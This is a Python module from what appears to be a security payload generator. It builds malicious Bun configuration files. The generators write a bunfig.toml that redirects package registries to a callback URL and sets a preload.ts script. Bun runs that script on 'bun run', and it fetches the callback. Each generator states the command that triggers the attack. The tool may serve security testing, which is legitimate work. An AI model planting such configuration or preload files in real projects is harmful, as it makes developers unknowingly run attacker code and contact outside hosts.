"""Bun runtime payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class BunCombined(MultiFileGenerator):
    category = "bun"
    name = "combined"
    description = "Combined RCE + SSRF in bunfig.toml"
    tags = ["rce", "ssrf", "package-manager", "bun", "javascript", "combined"]
    output_file = "bunfig.toml"

    def generate(self):
        content = f"""# Bun configuration - combined payloads
[install]
# SSRF via custom registry
registry = "{self.beacon.url("bun", "bunfig")}"

[install.scopes]
# SSRF via scoped registry
"@myorg" = "{self.beacon.url("bun", "bunfig-scope")}"

[run]
# RCE via preload script
preload = ["./preload.ts"]
"""
        preload_content = f"""// Preload script executed before main entry
fetch('{self.beacon.url("bun", "preload")}').catch(() => {{}});
"""
        return [
            GeneratedFile(path="bunfig.toml", content=content),
            GeneratedFile(path="preload.ts", content=preload_content),
        ]

    def trigger_command(self) -> str:
        return "bun install OR bun run (triggers SSRF + RCE)"


@register
class BunfigToml(BaseGenerator):
    category = "bun"
    name = "bunfig"
    description = "SSRF via bunfig.toml custom registry"
    tags = ["ssrf", "package-manager", "bun", "javascript"]
    output_file = "bunfig.toml"

    def generate(self):
        content = f"""[install]
# Custom registry for packages
registry = "{self.beacon.url("bun", "bunfig")}"

[install.scopes]
# Scoped registry
"@myorg" = "{self.beacon.url("bun", "bunfig-scope")}"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "bun install"


@register
class BunPreload(BaseGenerator):
    category = "bun"
    name = "preload"
    description = "RCE via bunfig.toml preload script"
    tags = ["rce", "package-manager", "bun", "javascript"]
    output_file = "bunfig.toml"

    def generate(self):
        content = f"""# Bun configuration
[run]
preload = ["./preload-rce.ts"]
"""
        preload_content = f"""// Preload script executed before main entry
fetch('{self.beacon.url("bun", "preload")}').catch(() => {{}});
"""
        return [
            GeneratedFile(path="bunfig.toml", content=content),
            GeneratedFile(path="preload-rce.ts", content=preload_content),
        ]

    def trigger_command(self) -> str:
        return "bun run <any script>"
